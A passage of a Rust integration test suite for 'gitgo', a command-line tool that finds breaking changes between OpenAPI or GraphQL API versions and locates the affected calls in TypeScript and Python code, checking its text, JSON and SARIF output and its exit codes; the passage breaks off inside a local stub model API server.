//! Runs the built `gitgo` binary against a temporary repository and the
//! Stripe fixtures.

use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{SystemTime, UNIX_EPOCH};

use pretty_assertions::assert_eq;
use serde_json::Value;

const OLD: &str = concat!(
    env!("CARGO_MANIFEST_DIR"),
    "/../gitgo-spec/tests/fixtures/stripe-2022-08-01.json"
);
const NEW: &str = concat!(
    env!("CARGO_MANIFEST_DIR"),
    "/../gitgo-spec/tests/fixtures/stripe-2022-11-15.json"
);

const CHECKOUT_TS: &str = "import Stripe from 'stripe';

const stripe = new Stripe(process.env.STRIPE_KEY!, { apiVersion: '2022-08-01' });

export async function chargeId(id: string) {
  const pi = await stripe.paymentIntents.retrieve(id);
  return pi.charges.data[0].id;
}

export async function refund(chargeId: string) {
  return stripe.charges.refund(chargeId, { amount: 100 });
}

export async function create() {
  return stripe.paymentIntents.create({ amount: 100, currency: 'usd', capture_method: 'manual' });
}
";

const BILLING_PY: &str = "import stripe


def charge_id(intent_id):
    pi = stripe.PaymentIntent.retrieve(intent_id)
    return pi.charges.data[0].id


def refund(charge_id):
    return stripe.Charge.refund(charge_id, amount=100)
";

struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        static COUNTER: AtomicU64 = AtomicU64::new(0);
        let n = COUNTER.fetch_add(1, Ordering::Relaxed);
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map_or(0, |d| d.as_nanos());
        let path = std::env::temp_dir().join(format!(
            "gitgo-cli-{tag}-{}-{nanos}-{n}",
            std::process::id()
        ));
        std::fs::create_dir_all(&path).expect("create temp dir");
        Self(path)
    }

    fn write(&self, relative: &str, content: &str) -> PathBuf {
        let path = self.0.join(relative);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).expect("create parent dir");
        }
        std::fs::write(&path, content).expect("write file");
        path
    }

    fn path(&self) -> &str {
        self.0.to_str().expect("utf-8 temp path")
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _removed = std::fs::remove_dir_all(&self.0);
    }
}

fn repo() -> TempDir {
    let dir = TempDir::new("repo");
    dir.write("src/checkout.ts", CHECKOUT_TS);
    dir.write("app/billing.py", BILLING_PY);
    dir
}

fn gitgo(args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(args)
        .output()
        .expect("run gitgo")
}

fn stdout(output: &Output) -> String {
    String::from_utf8(output.stdout.clone()).expect("utf-8 stdout")
}

fn stderr(output: &Output) -> String {
    String::from_utf8(output.stderr.clone()).expect("utf-8 stderr")
}

fn json(output: &Output) -> Value {
    serde_json::from_slice(&output.stdout).expect("stdout is JSON")
}

/// Exit code 2 with exactly one line on stderr, starting `gitgo: `.
fn assert_usage_error(output: &Output) -> String {
    assert_eq!(output.status.code(), Some(2), "{output:?}");
    let err = stderr(output);
    assert_eq!(err.lines().count(), 1, "stderr: {err}");
    assert!(err.starts_with("gitgo: "), "stderr: {err}");
    err
}

#[test]
fn scan_prints_impacts_grouped_by_file_and_fails_on_breaking() {
    let dir = repo();
    let output = gitgo(&["scan", dir.path(), "--from", OLD, "--to", NEW]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let text = stdout(&output);
    let lines: Vec<&str> = text.lines().collect();
    assert_eq!(
        lines,
        [
            "app/billing.py:6:12  BREAKING  response-property-removed  PaymentIntent.charges was removed (GET /v1/payment_intents/{intent})",
            "app/billing.py:10:12  BREAKING  operation-removed  POST /v1/charges/{charge}/refund was removed",
            "",
            "src/checkout.ts:7:10  BREAKING  response-property-removed  PaymentIntent.charges was removed (GET /v1/payment_intents/{intent})",
            "src/checkout.ts:11:10  BREAKING  operation-removed  POST /v1/charges/{charge}/refund was removed",
            "src/checkout.ts:15:71  INFO  request-enum-value-added  enum value \"automatic_async\" was added to $.capture_method in request body (application/x-www-form-urlencoded) (POST /v1/payment_intents)",
            "",
            "5 impacts (4 breaking, 0 risky, 1 info) in 2 files; 2 files scanned, 0 skipped, 7 API usages; spec 2022-08-01 -> 2022-11-15",
        ]
    );
    assert_eq!(stderr(&output), "");
}

#[test]
fn fail_on_controls_the_exit_code() {
    let dir = repo();
    let run = |fail_on: &str| {
        gitgo(&[
            "scan",
            dir.path(),
            "--from",
            OLD,
            "--to",
            NEW,
            "--fail-on",
            fail_on,
        ])
        .status
        .code()
    };
    assert_eq!(run("never"), Some(0));
    assert_eq!(run("risky"), Some(1));
    assert_eq!(run("breaking"), Some(1));

    let clean = TempDir::new("clean");
    clean.write(
        "src/math.ts",
        "export const add = (a: number, b: number) => a + b;\n",
    );
    let output = gitgo(&["scan", clean.path(), "--from", OLD, "--to", NEW]);
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    assert_eq!(
        stdout(&output),
        "0 impacts (0 breaking, 0 risky, 0 info) in 0 files; 1 file scanned, 0 skipped, 0 API usages; spec 2022-08-01 -> 2022-11-15\n"
    );
}

#[test]
fn scan_json_is_the_full_report() {
    let dir = repo();
    let output = gitgo(&[
        "scan",
        dir.path(),
        "--from",
        OLD,
        "--to",
        NEW,
        "--format",
        "json",
    ]);
    assert_eq!(output.status.code(), Some(1));
    let report = json(&output);
    assert_eq!(report["from_version"], "2022-08-01");
    assert_eq!(report["to_version"], "2022-11-15");
    assert_eq!(report["summary"]["impacts"], 5);
    assert_eq!(report["summary"]["breaking"], 4);
    assert_eq!(report["diff_summary"]["breaking"], 8);
    assert_eq!(report["files_scanned"], 2);
    assert_eq!(report["usages"].as_array().map(Vec::len), Some(7));
    // findings[] is what an agent reads: one-based, as the text output prints.
    let findings = report["findings"].as_array().expect("findings array");
    let located: Vec<_> = findings
        .iter()
        .map(|f| {
            format!(
                "{} {}",
                f["location"].as_str().unwrap(),
                f["rule_id"].as_str().unwrap()
            )
        })
        .collect();
    assert_eq!(
        located,
        [
            "app/billing.py:6:12 response-property-removed",
            "app/billing.py:10:12 operation-removed",
            "src/checkout.ts:7:10 response-property-removed",
            "src/checkout.ts:11:10 operation-removed",
            "src/checkout.ts:15:71 request-enum-value-added",
        ]
    );
    assert_eq!(findings[2]["line"], 7);
    assert_eq!(findings[2]["column"], 10);
    assert_eq!(findings[2]["severity"], "breaking");
    let impacts = report["impacts"].as_array().expect("impacts array");
    assert_eq!(impacts.len(), 5);
    let first = &impacts[0];
    assert_eq!(first["confidence"], "exact");
    assert_eq!(first["change"]["severity"], "breaking");
    assert_eq!(
        first["field"]["path"],
        serde_json::json!([
            {"segment": "property", "name": "charges"},
            {"segment": "property", "name": "data"},
            {"segment": "items"},
            {"segment": "property", "name": "id"}
        ])
    );
    assert_eq!(first["usage"]["sdk_path"], "PaymentIntent.retrieve");
    assert_eq!(
        first["usage"]["operation"]["path"],
        "/v1/payment_intents/{intent}"
    );
}

#[test]
fn sarif_output_is_valid_for_code_scanning() {
    let dir = repo();
    let output = gitgo(&[
        "scan",
        dir.path(),
        "--from",
        OLD,
        "--to",
        NEW,
        "--format",
        "sarif",
    ]);
    assert_eq!(output.status.code(), Some(1));
    let sarif = json(&output);
    assert_eq!(sarif["version"], "2.1.0");
    assert_eq!(
        sarif["$schema"],
        "https://json.schemastore.org/sarif-2.1.0.json"
    );
    let run = &sarif["runs"][0];
    assert_eq!(run["tool"]["driver"]["name"], "gitgo");
    assert_eq!(run["columnKind"], "utf16CodeUnits");
    let rules: Vec<&str> = run["tool"]["driver"]["rules"]
        .as_array()
        .expect("rules")
        .iter()
        .map(|r| r["id"].as_str().expect("rule id"))
        .collect();
    assert_eq!(
        rules,
        [
            "operation-removed",
            "request-enum-value-added",
            "response-property-removed"
        ]
    );
    let results = run["results"].as_array().expect("results");
    assert_eq!(results.len(), 5);
    let first = &results[0];
    assert_eq!(first["ruleId"], "response-property-removed");
    assert_eq!(first["ruleIndex"], 2);
    assert_eq!(first["level"], "error");
    assert!(
        first["message"]["text"]
            .as_str()
            .is_some_and(|t| t.contains("PaymentIntent.charges was removed"))
    );
    let location = &first["locations"][0]["physicalLocation"];
    assert_eq!(location["artifactLocation"]["uri"], "app/billing.py");
    assert_eq!(location["artifactLocation"]["uriBaseId"], "%SRCROOT%");
    let region = &location["region"];
    assert_eq!(
        (
            &region["startLine"],
            &region["startColumn"],
            &region["endLine"],
            &region["endColumn"]
        ),
        (
            &Value::from(6),
            &Value::from(12),
            &Value::from(6),
            &Value::from(33)
        )
    );
    let levels: Vec<&str> = results
        .iter()
        .map(|r| r["level"].as_str().expect("level"))
        .collect();
    assert_eq!(levels, ["error", "error", "error", "error", "note"]);
    for result in results {
        let id = result["ruleId"].as_str().expect("rule id");
        let index = usize::try_from(result["ruleIndex"].as_u64().expect("index")).expect("fits");
        assert_eq!(rules[index], id);
    }
}

#[test]
fn diff_reports_changes_with_the_same_exit_policy() {
    let output = gitgo(&["diff", OLD, NEW]);
    assert_eq!(output.status.code(), Some(1));
    let text = stdout(&output);
    assert!(
        text.contains("BREAKING  operation-removed  POST /v1/charges/{charge}/refund"),
        "{text}"
    );
    assert!(
        text.ends_with(
            "2022-08-01 -> 2022-11-15: 8 breaking, 5 risky, 7 info; 7 operations broken\n"
        ),
        "{text}"
    );

    let output = gitgo(&["diff", OLD, NEW, "--format", "json", "--fail-on", "never"]);
    assert_eq!(output.status.code(), Some(0));
    let diff = json(&output);
    assert_eq!(diff["changes"].as_array().map(Vec::len), Some(20));
    assert_eq!(diff["summary"]["breaking"], 8);
    assert!(
        diff["changes"]
            .as_array()
            .expect("changes")
            .iter()
            .any(|c| c["rule_id"] == "operation-removed")
    );

    let output = gitgo(&["diff", OLD, OLD]);
    assert_eq!(output.status.code(), Some(0));
    assert_eq!(
        stdout(&output),
        "2022-08-01 -> 2022-08-01: 0 breaking, 0 risky, 0 info; 0 operations broken\n"
    );
}

#[test]
fn usages_says_which_languages_it_reads_when_it_finds_none() {
    let dir = TempDir::new("rust-only");
    dir.write("src/main.rs", "fn main() {}\n");
    let output = gitgo(&["usages", dir.path()]);
    assert_eq!(output.status.code(), Some(0));
    let text = stdout(&output);
    assert!(text.contains("0 files scanned"), "{text}");
    assert!(
        text.contains("No TypeScript, JavaScript or Python source here"),
        "{text}"
    );
}

#[test]
fn usages_lists_what_the_scanner_finds() {
    let dir = repo();
    let output = gitgo(&["usages", dir.path()]);
    assert_eq!(output.status.code(), Some(0));
    let text = stdout(&output);
    assert!(text.contains(
        "src/checkout.ts:6:20  stripe  call  paymentIntents.retrieve  GET /v1/payment_intents/{id}\n"
    ), "{text}");
    assert!(
        text.contains(
            "app/billing.py:10:12  stripe  call  Charge.refund  POST /v1/charges/{id}/refund\n"
        ),
        "{text}"
    );
    assert!(
        text.contains("src/checkout.ts:3:66  stripe  version_pin  2022-08-01\n"),
        "{text}"
    );
    assert!(
        text.ends_with("7 API usages in 2 files; 2 files scanned, 0 skipped\n"),
        "{text}"
    );

    let output = gitgo(&["usages", dir.path(), "--format", "json"]);
    assert_eq!(output.status.code(), Some(0));
    let usages = json(&output);
    assert_eq!(usages["files_scanned"], 2);
    assert_eq!(usages["usages"].as_array().map(Vec::len), Some(7));
    assert_eq!(usages["usages"][0]["span"]["file"], "app/billing.py");
    let first_line = text.lines().next().unwrap();
    let call = &usages["calls"][0];
    assert!(
        first_line.starts_with(&format!("{}  ", call["location"].as_str().unwrap())),
        "{first_line} vs {call}"
    );
    assert_eq!(
        call["line"].as_u64().unwrap(),
        usages["usages"][0]["span"]["start"]["line"]
            .as_u64()
            .unwrap()
            + 1
    );
}

#[test]
fn yaml_specs_are_accepted() {
    let specs = TempDir::new("yaml");
    let old = specs.write(
        "old.yaml",
        "openapi: 3.0.0\ninfo: {title: Stripe API, version: '2022-08-01'}\npaths:\n  \
         /v1/charges/{charge}/refund:\n    post:\n      responses:\n        '200': {description: ok}\n  \
         /v1/customers/{customer}:\n    get:\n      responses:\n        '200': {description: ok}\n",
    );
    let new = specs.write(
        "new.yaml",
        "openapi: 3.0.0\ninfo: {title: Stripe API, version: '2022-11-15'}\npaths:\n  \
         /v1/customers/{customer}:\n    get:\n      responses:\n        '200': {description: ok}\n",
    );
    let dir = repo();
    let output = gitgo(&[
        "scan",
        dir.path(),
        "--from",
        old.to_str().expect("utf-8"),
        "--to",
        new.to_str().expect("utf-8"),
    ]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let text = stdout(&output);
    assert_eq!(text.matches("operation-removed").count(), 2, "{text}");
}

#[test]
fn usage_and_io_errors_exit_2_with_one_line() {
    let dir = repo();
    let err = assert_usage_error(&gitgo(&[
        "scan",
        dir.path(),
        "--from",
        "/nonexistent/old.json",
        "--to",
        NEW,
    ]));
    assert!(
        err.starts_with("gitgo: cannot read /nonexistent/old.json:"),
        "{err}"
    );

    let not_openapi = TempDir::new("bad-spec");
    let bad = not_openapi.write("bad.json", "{\"swagger\": \"2.0\"}");
    let err = assert_usage_error(&gitgo(&["diff", bad.to_str().expect("utf-8"), NEW]));
    assert!(err.contains("unsupported API description version"), "{err}");

    let err = assert_usage_error(&gitgo(&[
        "scan",
        "/nonexistent/repo",
        "--from",
        OLD,
        "--to",
        NEW,
    ]));
    assert!(
        err.starts_with("gitgo: cannot scan /nonexistent/repo:"),
        "{err}"
    );

    assert_usage_error(&gitgo(&["scan", dir.path(), "--to", NEW]));
    assert_usage_error(&gitgo(&[
        "scan",
        dir.path(),
        "--from",
        OLD,
        "--to",
        NEW,
        "--bogus",
    ]));
    assert_usage_error(&gitgo(&[
        "scan",
        dir.path(),
        "--from",
        OLD,
        "--to",
        NEW,
        "--format",
        "xml",
    ]));
    assert_usage_error(&gitgo(&["frobnicate"]));
    assert_usage_error(&gitgo(&[]));

    let help = gitgo(&["--help"]);
    assert_eq!(help.status.code(), Some(0));
    assert!(stdout(&help).contains("scan"));
}

#[test]
fn a_single_file_path_is_scanned() {
    let dir = repo();
    let file = Path::new(dir.path()).join("src/checkout.ts");
    let output = gitgo(&[
        "scan",
        file.to_str().expect("utf-8"),
        "--from",
        OLD,
        "--to",
        NEW,
        "--format",
        "sarif",
    ]);
    assert_eq!(output.status.code(), Some(1));
    let sarif = json(&output);
    let results = sarif["runs"][0]["results"].as_array().expect("results");
    assert_eq!(results.len(), 3);
    assert_eq!(
        results[0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
        "checkout.ts"
    );
    assert_eq!(
        results[0]["locations"][0]["physicalLocation"]["region"]["endColumn"],
        31
    );
}

#[test]
fn skipped_files_are_listed_and_strict_fails_on_them() {
    let dir = repo();
    dir.write(
        "src/api.ts",
        "// @generated by openapi-generator. DO NOT EDIT.\nimport Stripe from 'stripe';\n",
    );
    dir.write("src/checkout.test.ts", CHECKOUT_TS);

    let output = gitgo(&["usages", dir.path()]);
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let text = stdout(&output);
    assert!(
        text.contains(
            "Skipped:\n  src/api.ts  marked as generated\n  src/checkout.test.ts  test file (scan with tests included to read it)\n"
        ),
        "{text}"
    );
    assert!(
        text.ends_with("7 API usages in 2 files; 2 files scanned, 2 skipped\n"),
        "{text}"
    );

    // A generated file is in scope: strict fails, after printing the report.
    let output = gitgo(&["usages", dir.path(), "--strict"]);
    assert_eq!(output.status.code(), Some(2), "{output:?}");
    assert!(stdout(&output).contains("Skipped:"));
    assert_eq!(
        stderr(&output),
        "gitgo: --strict: 0 paths could not be read and 1 source file was skipped\n"
    );
    let output = gitgo(&["scan", dir.path(), "--from", OLD, "--to", NEW, "--strict"]);
    assert_eq!(output.status.code(), Some(2), "{output:?}");

    // Test files are policy: strict passes once the generated file is gone,
    // and --include-tests reads them.
    std::fs::remove_file(Path::new(dir.path()).join("src/api.ts")).expect("remove");
    let output = gitgo(&["usages", dir.path(), "--strict"]);
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let output = gitgo(&["usages", dir.path(), "--include-tests", "--format", "json"]);
    let usages = json(&output);
    assert_eq!(usages["files_scanned"], 3);
    assert_eq!(usages["skipped"], serde_json::json!([]));
}

#[test]
fn sarif_and_json_carry_skipped_files() {
    let dir = repo();
    dir.write(
        "src/api.ts",
        "// Code generated by protoc-gen-ts. DO NOT EDIT.\nimport Stripe from 'stripe';\n",
    );
    let output = gitgo(&[
        "scan",
        dir.path(),
        "--from",
        OLD,
        "--to",
        NEW,
        "--format",
        "sarif",
    ]);
    let sarif = json(&output);
    let notes = &sarif["runs"][0]["invocations"][0]["toolExecutionNotifications"];
    assert_eq!(notes.as_array().map(Vec::len), Some(1), "{notes}");
    assert_eq!(notes[0]["level"], "warning");
    assert_eq!(
        notes[0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
        "src/api.ts"
    );
    assert_eq!(notes[0]["properties"]["reason"], "generated");

    let output = gitgo(&[
        "scan",
        dir.path(),
        "--from",
        OLD,
        "--to",
        NEW,
        "--format",
        "json",
    ]);
    let report = json(&output);
    assert_eq!(
        report["skipped"],
        serde_json::json!([{"path": "src/api.ts", "reason": "generated"}])
    );
    assert_eq!(report["files_skipped"], 1);
}

#[cfg(unix)]
#[test]
fn an_endless_spec_file_is_refused_not_read_forever() {
    let output = Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(["diff", "/dev/zero", "/dev/zero"])
        .env("GITGO_MAX_SPEC_BYTES", "4096")
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(2));
    let err = String::from_utf8_lossy(&output.stderr);
    assert!(err.contains("/dev/zero is larger than 4096 bytes"), "{err}");
}

const SCHEMA_OLD_INTROSPECTION: &str = r#"{"data":{"__schema":{"queryType":{"name":"QueryRoot"},"mutationType":{"name":"Mutation"},"subscriptionType":null,"types":[
  {"kind":"OBJECT","name":"QueryRoot","fields":[{"name":"shop","args":[],"type":{"kind":"NON_NULL","name":null,"ofType":{"kind":"OBJECT","name":"Shop","ofType":null}},"isDeprecated":false,"deprecationReason":null}],"inputFields":null,"interfaces":[],"enumValues":null,"possibleTypes":null},
  {"kind":"OBJECT","name":"Mutation","fields":[{"name":"inventorySetQuantities","args":[{"name":"input","type":{"kind":"NON_NULL","name":null,"ofType":{"kind":"INPUT_OBJECT","name":"InventorySetQuantitiesInput","ofType":null}},"defaultValue":null,"isDeprecated":false,"deprecationReason":null}],"type":{"kind":"OBJECT","name":"InventorySetQuantitiesPayload","ofType":null},"isDeprecated":false,"deprecationReason":null}],"inputFields":null,"interfaces":[],"enumValues":null,"possibleTypes":null},
  {"kind":"OBJECT","name":"Shop","fields":[{"name":"name","args":[],"type":{"kind":"NON_NULL","name":null,"ofType":{"kind":"SCALAR","name":"String","ofType":null}},"isDeprecated":false,"deprecationReason":null}],"inputFields":null,"interfaces":[],"enumValues":null,"possibleTypes":null},
  {"kind":"INPUT_OBJECT","name":"InventorySetQuantitiesInput","fields":null,"inputFields":[
    {"name":"name","type":{"kind":"NON_NULL","name":null,"ofType":{"kind":"SCALAR","name":"String","ofType":null}},"defaultValue":null,"isDeprecated":false,"deprecationReason":null},
    {"name":"ignoreCompareQuantity","type":{"kind":"SCALAR","name":"Boolean","ofType":null},"defaultValue":null,"isDeprecated":false,"deprecationReason":null}],"interfaces":null,"enumValues":null,"possibleTypes":null},
  {"kind":"OBJECT","name":"InventorySetQuantitiesPayload","fields":[{"name":"id","args":[],"type":{"kind":"SCALAR","name":"ID","ofType":null},"isDeprecated":false,"deprecationReason":null}],"inputFields":null,"interfaces":[],"enumValues":null,"possibleTypes":null}]}}}"#;

const SCHEMA_NEW_SDL: &str = "
type QueryRoot { shop: Shop! }
type Mutation { inventorySetQuantities(input: InventorySetQuantitiesInput!): InventorySetQuantitiesPayload }
type Shop { name: String }
input InventorySetQuantitiesInput { name: String! reason: String! }
type InventorySetQuantitiesPayload { id: ID }
schema { query: QueryRoot mutation: Mutation }
";

const REMIX_ROUTE: &str = "import { shopifyApp } from '@shopify/shopify-app-remix/server';

const shopify = shopifyApp({ apiKey: 'key' });

export async function action({ request }) {
  const { admin } = await shopify.authenticate.admin(request);
  await admin.graphql(`#graphql
    query { shop { name } }`);
  return admin.graphql(
    `#graphql
    mutation Set($input: InventorySetQuantitiesInput!) { inventorySetQuantities(input: $input) { id } }`,
    { variables: { input: { name: 'available', ignoreCompareQuantity: true } } },
  );
}
";

#[test]
fn graphql_schemas_diff_and_scan() {
    let dir = TempDir::new("graphql");
    let old = dir.write("schemas/old.json", SCHEMA_OLD_INTROSPECTION);
    let new = dir.write("schemas/new.graphql", SCHEMA_NEW_SDL);
    let (old, new) = (old.to_str().unwrap(), new.to_str().unwrap());

    // Introspection JSON and SDL are both schemas, told apart from OpenAPI.
    let output = gitgo(&["diff", old, new]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let text = stdout(&output);
    for message in [
        "field `Shop.name` may now return null (`String!` to `String`)",
        "input field `InventorySetQuantitiesInput.ignoreCompareQuantity` was removed",
        "new required input field `InventorySetQuantitiesInput.reason: String!`",
    ] {
        assert!(text.contains(message), "{text}");
    }
    assert!(
        text.ends_with(
            "\nold.json -> new.graphql: 3 breaking, 0 risky, 0 info; 2 operations broken\n"
        ),
        "{text}"
    );
    assert_eq!(gitgo(&["diff", new, new]).status.code(), Some(0));

    // An OpenAPI document and a schema cannot be compared.
    let err = assert_usage_error(&gitgo(&["diff", OLD, new]));
    assert!(
        err.contains("not the same kind of API description"),
        "{err}"
    );

    // Impacts land on the fields and variable values the calls send.
    let app = TempDir::new("graphql-app");
    app.write("app/routes/app.inventory.tsx", REMIX_ROUTE);
    let output = gitgo(&["scan", app.path(), "--from", old, "--to", new]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let text = stdout(&output);
    let lines: Vec<&str> = text.lines().collect();
    assert!(
        lines[0].starts_with("app/routes/app.inventory.tsx:8:20  BREAKING  response-became-nullable  field `Shop.name` may now return null"),
        "{text}"
    );
    assert!(
        lines[1].starts_with("app/routes/app.inventory.tsx:12:20  BREAKING  request-required-property-added  new required input field `InventorySetQuantitiesInput.reason: String!`"),
        "{text}"
    );
    assert!(
        lines[2].starts_with("app/routes/app.inventory.tsx:12:48  BREAKING  request-property-removed  input field `InventorySetQuantitiesInput.ignoreCompareQuantity` was removed"),
        "{text}"
    );
    assert!(
        text.contains("\n3 impacts (3 breaking, 0 risky, 0 info) in 1 file; "),
        "{text}"
    );

    // A client known by name only (`authenticate` from a module the scan
    // cannot read) is matched only under --include-heuristic, as unsure.
    let unsure = TempDir::new("graphql-unsure");
    unsure.write("app/routes/app.shop.tsx", REMIX_ROUTE_NAME_ONLY);
    let output = gitgo(&["scan", unsure.path(), "--from", old, "--to", new]);
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let output = gitgo(&[
        "scan",
        unsure.path(),
        "--from",
        old,
        "--to",
        new,
        "--include-heuristic",
    ]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let text = stdout(&output);
    assert!(
        text.starts_with("app/routes/app.shop.tsx:6:40  BREAKING  response-became-nullable  field `Shop.name` may now return null"),
        "{text}"
    );
    assert!(text.contains("; matched by field name only"), "{text}");
}

/// A Remix route whose one query selects `orders { status }` `reads` times.
fn status_route(reads: usize) -> String {
    format!(
        "import {{ shopifyApp }} from '@shopify/shopify-app-remix/server';

const shopify = shopifyApp({{ apiKey: 'key' }});

export async function loader({{ request }}) {{
  const {{ admin }} = await shopify.authenticate.admin(request);
  return admin.graphql(`#graphql
    query {{ orders {{ {} }} }}`);
}}
",
        vec!["status"; reads].join(" ")
    )
}

/// `Status` gaining `added` values.
fn status_schemas(dir: &TempDir, added: usize) -> (String, String) {
    let old = dir.write(
        "schemas/old.graphql",
        "type Query { orders: [Order] } type Order { status: Status } enum Status { A }",
    );
    let values: Vec<String> = (0..added).map(|i| format!("V{i}")).collect();
    let new = dir.write(
        "schemas/new.graphql",
        &format!(
            "type Query {{ orders: [Order] }} type Order {{ status: Status }} enum Status {{ A {} }}",
            values.join(" ")
        ),
    );
    (
        old.to_str().unwrap().to_owned(),
        new.to_str().unwrap().to_owned(),
    )
}

/// Each selection meets each new value: 200 selections of a field whose
/// enum gains 200 values make 40,000 impacts from a 1.5 KB document. Past
/// the per-file cap the scan fails, says why, and prints no list, since a
/// cut list would read as the full one.
#[test]
fn a_graphql_match_past_its_cap_fails_and_prints_no_list() {
    let schemas = TempDir::new("graphql-cap");
    let (old, new) = status_schemas(&schemas, 200);
    let app = TempDir::new("graphql-cap-app");
    app.write("app/routes/app.orders.tsx", &status_route(200));
    for format in ["text", "json", "sarif"] {
        let output = gitgo(&[
            "scan",
            app.path(),
            "--from",
            &old,
            "--to",
            &new,
            "--format",
            format,
        ]);
        assert_eq!(output.status.code(), Some(2), "{format}: {output:?}");
        assert!(output.stdout.is_empty(), "{format}: {output:?}");
        let err = String::from_utf8_lossy(&output.stderr);
        assert!(
            err.contains(
                "gitgo: the GraphQL match stopped short (more than 2000 impacts in app/routes/app.orders.tsx); nothing printed, because the list would be incomplete"
            ),
            "{format}: {err}"
        );
    }

    // Under the cap every impact is listed, as before.
    let schemas = TempDir::new("graphql-under-cap");
    let (old, new) = status_schemas(&schemas, 40);
    let app = TempDir::new("graphql-under-cap-app");
    app.write("app/routes/app.orders.tsx", &status_route(40));
    let output = gitgo(&["scan", app.path(), "--from", &old, "--to", &new]);
    assert_ne!(output.status.code(), Some(2), "{output:?}");
    let text = stdout(&output);
    assert!(
        text.lines()
            .filter(|l| l.starts_with("app/routes/app.orders.tsx:"))
            .count()
            > 0,
        "{text}"
    );
}

const REMIX_ROUTE_NAME_ONLY: &str = "import { authenticate } from '../shopify.server';
import '@shopify/shopify-app-remix/adapters/node';

export async function loader({ request }) {
  const { admin } = await authenticate.admin(request);
  return admin.graphql(`query { shop { name } }`);
}
";

/// gitgo-scenario-action-openapi PR #1: `Order.customer_email` dropped from
/// the repository's own Orders API. `client/orders.ts` reads it through a
/// `fetch` wrapper; the scan found no calls, and `diff` named the field by
/// its JSON path (`$.data[].customer_email in response 200 ...`).
#[test]
fn a_plain_http_client_of_the_repository_api_is_checked() {
    let fixtures = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../gitgo-ast/tests/fixtures/openapi/orders"
    );
    let old = format!("{fixtures}/openapi.old.yaml");
    let new = format!("{fixtures}/openapi.yaml");
    let dir = TempDir::new("orders");
    dir.write(
        "client/orders.ts",
        &std::fs::read_to_string(format!("{fixtures}/client/orders.ts")).expect("fixture"),
    );
    let output = gitgo(&["scan", dir.path(), "--from", &old, "--to", &new]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let text = stdout(&output);
    assert!(
        text.lines().any(|l| l
            == "client/orders.ts:35:29  BREAKING  response-property-removed  Order.customer_email was removed (GET /orders/{orderId})"),
        "{text}"
    );
    let output = gitgo(&["diff", &old, &new, "--format=json"]);
    let messages: Vec<String> = json(&output)["changes"]
        .as_array()
        .expect("changes")
        .iter()
        .filter_map(|c| c["message"].as_str().map(str::to_owned))
        .collect();
    assert!(
        messages
            .iter()
            .any(|m| m == "Order.customer_email was removed"),
        "{messages:#?}"
    );
    assert!(!messages.iter().any(|m| m.contains("$.")), "{messages:#?}");
    // The same pull request renames `getOrder` to `retrieveOrder`: a
    // contract change, not one the `fetch` calls by path notice.
    assert!(
        messages.iter().any(|m| m
            == "operationId getOrder was renamed to retrieveOrder; clients generated from this \
                description no longer have a getOrder method"),
        "{messages:#?}"
    );
    assert!(!text.contains("operation-id-changed"), "{text}");
}

/// A description whose only change is a renamed operationId fails
/// `gitgo diff`, which the Action runs when `scan: false`.
#[test]
fn diff_fails_on_a_renamed_operation_id_alone() {
    let dir = TempDir::new("rename");
    let spec = |id: &str| {
        format!(
            "openapi: 3.0.3\ninfo: {{title: Orders, version: '1'}}\npaths:\n  /orders/{{orderId}}:\n    get:\n      operationId: {id}\n      responses:\n        '200': {{description: ok}}\n"
        )
    };
    dir.write("old.yaml", &spec("getOrder"));
    dir.write("new.yaml", &spec("retrieveOrder"));
    let old = format!("{}/old.yaml", dir.path());
    let new = format!("{}/new.yaml", dir.path());
    let output = gitgo(&["diff", &old, &new, "--format=json"]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let report = json(&output);
    let changes = report["changes"].as_array().expect("changes");
    assert_eq!(changes.len(), 1, "{report:#}");
    assert_eq!(changes[0]["severity"], "breaking");
    assert_eq!(changes[0]["rule_id"], "operation-id-changed");
    assert_eq!(
        changes[0]["location"]["surface"]["operation_id"],
        "retrieveOrder"
    );
}

/// Go: the syntax-tree scanner does not parse it, only `--model` reads it.
const CHARGE_GO: &str = "package billing

import \"github.com/stripe/stripe-go/v74/paymentintent\"

// ChargeID reads the first charge of a Stripe payment intent.
func ChargeID(id string) (string, error) {
\tpi, err := paymentintent.Get(id, nil)
\tif err != nil {
\t\treturn \"\", err
\t}
\treturn pi.Charges.Data[0].ID, nil
}
";

/// An OpenAI-compatible API on 127.0.0.1 that gives every request the same
/// answer. Returns its port.
fn stub_model_api(status: &'static str, answer: String) -> u16 {
    use std::io::{BufRead as _, BufReader, Read as _, Write as _};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind stub");
    let port = listener.local_addr().expect("stub address").port();
    std::thread::spawn(move || {
        for mut stream in listener.incoming().flatten() {
            let mut reader = BufReader::new(stream.try_clone().expect("clone stream"));
            let (mut length, mut expect) = (0, false);
            let mut line = String::new();
            while reader.read_line(&mut line).is_ok_and(|n| n > 2) {
                let lower = line.to_ascii_lowercase();
                if let Some(value) = lower.strip_prefix("content-length:") {
                    length = value.trim().parse().unwrap_or(0);
                }
                expect |= lower.starts_with("expect: 100-continue");
                line.clear();
            }
            // Read the request whole, so closing the socket resets nothing.
            if !expect {
                let mut request = vec![0; length];
                let _unread = reader.read_exact(&mut request);
            }
            let _closed = write!(
                stream,
